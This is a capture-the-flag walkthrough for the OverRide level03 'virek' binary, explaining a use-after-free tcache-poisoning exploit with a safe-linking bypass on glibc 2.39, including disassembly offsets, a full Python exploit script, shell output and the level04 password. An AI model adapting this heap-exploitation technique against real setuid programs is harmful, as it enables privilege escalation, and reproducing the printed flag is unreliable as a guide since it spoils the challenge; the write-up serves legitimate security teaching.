# OverRide - level03 (virek) Walkthrough

> 64-bit heap exploit — **tcache poisoning** (glibc 2.39, safe-linking) to overwrite a
> function pointer with the planted `win()`.
> **Result (level04 password): `v82y1ljphcb0is9rn4i8bxrtyscyjm4c`**

level03 is the first *heap* level. There is no stack overflow here; instead we abuse a
use-after-free to corrupt the allocator's free-list and make `malloc` hand us a chunk sitting
on top of a global function pointer.

---

## 0. Goal

`virek` is a **setuid binary** owned by `flag04`'s predecessor `flag03`:

```bash
$ ls -l ~/virek
-rwsr-x--- 1 flag03 level03 14472 ... virek      # the 's' = setuid flag03
```

As in every level, `main()` starts with `setreuid(geteuid(), geteuid())`, so once we get code
execution the shell is fully `flag03` and can read `/home/flag03/.pass` (the next password):

```
$ cat /home/flag03/.pass
v82y1ljphcb0is9rn4i8bxrtyscyjm4c
```

The program even hands us a **win function** on a plate:

```c
__attribute__((used)) static void win(void) { system("/bin/sh"); }
```

We never have to build a ROP chain or leak libc — we just need to *call* `win`.

---

## 1. Recon

### 1-1. Protections

```
Arch:    amd64-64-little
RELRO:   No RELRO
Stack:   No canary found
NX:      NX enabled
PIE:     PIE enabled (base randomized)
libc:    Ubuntu GLIBC 2.39  -> tcache + safe-linking + free() double-free key
```

PIE would normally mean we must leak the code base first — but `main()` prints it for us:

```c
printf("[VIREK] core @ %p\n", (void *)win);   // <-- free code-base leak
```

So `elf_base = leaked_win - offset(win)`.

### 1-2. The data structures (`virek.c`)

```c
static char   *nodes[16];       // heap chunk pointers  (in BSS)
static size_t  node_sz[16];     // their recorded sizes (in BSS)

static struct admin_s {
    char tag[24];
    void (*action)(void);       // <-- the target: a global function pointer
} g_admin;

static void node_sync(void) { g_admin.action(); }   // <-- our trigger
```

`main()` initialises `g_admin.action = default_action`. If we can flip it to `win`, then menu
option **5) sync** gives us a shell.

### 1-3. The bugs

```c
static void node_del(void) {
    ...
    free(nodes[i]);
    puts("[VIREK] node released.");    // ★ nodes[i] is NEVER cleared  -> use-after-free
}

static void node_edit(void) {
    ...
    printf("len: "); size_t n = (size_t)rd_long();
    read(STDIN_FILENO, nodes[i], n);   // ★ 'n' is attacker-chosen, node_sz[i] ignored
}
```

- **UAF**: after `del`, `nodes[i]` still points at the freed chunk, so `edit`/`view` keep working
  on freed memory. `view` on a freed chunk **reads** its heap metadata; `edit` **writes** it.
- **Unbounded edit**: `read(nodes[i], n)` with an attacker `n` is also a heap overflow, but the
  UAF alone is enough here.

---

## 2. Strategy: tcache poisoning

A freed small chunk goes into the per-thread **tcache**. Each tcache bin is a singly-linked list
whose "next" pointer (`fd`) lives in the **first 8 bytes of the freed chunk's user data** — exactly
the bytes our UAF `edit` can overwrite.

If we overwrite that `fd` with the address of `&g_admin`, then after two `malloc`s of the same
size the allocator hands back a chunk *located at* `&g_admin`. Writing to it overwrites
`g_admin.action`.

```
free list (tcache):   HEAD -> B -> A -> NULL
          poison B.fd:  HEAD -> B -> &g_admin
          malloc #1   ->  returns B,  HEAD -> &g_admin
          malloc #2   ->  returns &g_admin     <-- we now "own" g_admin
          edit        ->  g_admin.action = win
          sync        ->  win()  -> shell
```

### 2-1. Safe-linking (glibc ≥ 2.32)

The `fd` is **not** stored raw. It is mangled:

```
stored_fd = (chunk_addr >> 12) ^ next_ptr          # PROTECT_PTR
```

So to forge `fd -> &g_admin` we need `chunk_addr >> 12`, i.e. the chunk's **page number**. We get
it for free: the *first* chunk freed into an empty bin has `next = NULL`, so its stored `fd` is
simply `chunk_addr >> 12`. One `view` on that freed chunk leaks exactly the value we need —
nothing else to compute.

### 2-2. The 16-byte alignment check

Modern tcache refuses to return a mis-aligned chunk:

```c
if (!aligned_OK (e)) malloc_printerr ("malloc(): unaligned tcache chunk detected");
```

The target address we forge becomes the returned user pointer, so it **must be 16-byte aligned**.

```
g_admin        = elf_base + 0x4040     (0x4040 % 16 == 0  ✓  aligned)
g_admin.action = elf_base + 0x4058     (0x4058 % 16 == 8  ✗  NOT aligned)
```

So we aim the chunk at **`g_admin` (0x4040)**, not at `action` directly, and reach `action`
by writing `24` bytes of `tag` padding followed by `win`.

---

## 3. Key offsets (image-relative, found by disassembly)

```
0x12e9   win()                 (contains system("/bin/sh"); its address is printed at startup)
0x4040   g_admin               (struct start; 16-aligned)
+24      g_admin.action        (the function pointer node_sync() calls)
```

How they were found:

```asm
; node_sync(): the indirect call through g_admin.action
16fe:  call QWORD PTR [rip+0x2954]   # 4058      -> action @ 0x4058  => g_admin @ 0x4040

; main(): initialises the struct
141f:  mov [rip+0x2c32], rax         # 4058      (= default_action)
143a:  mov [rip+0x2bff], rax         # 4040      (= "TESSIER-ASHPOOL" tag)

; win(): the one function that calls system
12e9:  endbr64 ...
1301:  lea rdi,[rip+0xcfc]           # 2004  "/bin/sh"
1308:  call system@plt
```

---

## 4. The exploit (walk the free-list by hand)

```python
CHUNK = 0x100                     # one tcache size class for everything
win   = leak_from("core @ ")      # printed address of win()
base  = win - 0x12e9
gadmin = base + 0x4040

# --- leak the heap page via a lone freed chunk (safe-linking: fd == addr>>12) ---
new(0, CHUNK); new(1, CHUNK)      # chunks A, B
delete(0)                         # bin: A      (A.fd = A>>12, next=NULL)
heap_page = u64(view(0, 8))       # == A_addr >> 12

# --- poison the free-list head's fd to point at g_admin ---
delete(1)                         # bin: B -> A        (count = 2)
edit(1, p64(heap_page ^ gadmin))  # B.fd -> &g_admin   (PROTECT_PTR)

# --- two allocations: the 2nd is served AT &g_admin ---
new(2, CHUNK)                     # returns B
new(3, CHUNK)                     # returns &g_admin   (0x4040 -> passes alignment check)

# --- overwrite g_admin.action and fire ---
edit(3, b'A'*24 + p64(win))       # tag[24] padding, then action = win
sync()                            # g_admin.action() == win() -> shell
```

Two details worth calling out:

- **`count = 2` matters.** `malloc` only serves from tcache while `counts[bin] > 0`. One `malloc`
  decrements it; if we had freed only one chunk the *second* allocation (the one that lands on
  `g_admin`) would miss the tcache entirely. That is why we free **both** A and B before the two
  allocations.
- **Same-page assumption.** We leak `A>>12` but poison `B.fd`, which needs `B>>12`. A and B are
  adjacent chunks allocated back-to-back, so they share a page and `B>>12 == A>>12`. (Verified at
  runtime.)

---

## 5. One gotcha when scripting it

After choosing **5) sync**, do **not** immediately send the shell command. `rd_long()` reads with
`read(fd, buf, 31)`, and a single `read` will happily grab `"5\n"` *plus* the first 29 bytes of
your next line — so the shell receives a truncated command:

```
/bin/sh: 1: lag03/.pass: not found      # "...cat /home/f" was eaten by rd_long's read()
```

A short `sleep` after sending `5` (so the menu's `read` completes first) fixes it cleanly.

---

## 6. Result

```
$ python3 exploit.py
[+] win()    = 0x57025c33c2e9
[+] elf base = 0x57025c33b000
[+] g_admin  = 0x57025c33f040  (action @ 0x57025c33f058)
[+] heap page = 0x57026622b
uid=1015(flag03) gid=1006(level03) groups=1006(level03),1001(levelgroup)
FLAG03:
v82y1ljphcb0is9rn4i8bxrtyscyjm4c
```

**level04 password: `v82y1ljphcb0is9rn4i8bxrtyscyjm4c`**  (verified: logs in as `level04`).

---

## 7. One-line summary (for review)

```
UAF (node_del never clears the pointer) + safe-linking tcache
  └─ free A -> view A -> leak (A >> 12)          (heap page, what PROTECT_PTR needs)
      └─ free B -> edit B.fd = (A>>12) ^ &g_admin   (forge free-list "next")
          └─ malloc, malloc -> 2nd chunk == &g_admin   (0x4040, 16-aligned)
              └─ edit: g_admin.action = win
                  └─ sync -> win() -> system("/bin/sh")
                      └─ setreuid in main() => shell is flag03 => read /home/flag03/.pass
```

**Takeaways**
- PIE is defeated for free when the program prints a code pointer (`win`).
- tcache `fd` lives in the freed chunk's user data → a UAF write is a free-list poison.
- Safe-linking only needs the chunk's **page** (`addr >> 12`); the first chunk in an empty bin
  leaks exactly that (its `fd` with `next == NULL`).
- Point the forged chunk at a **16-aligned** address (`g_admin`), then pad to reach the
  mis-aligned field (`action`).
- Keep the tcache **count ≥ 2** so both allocations are served from the poisoned bin.
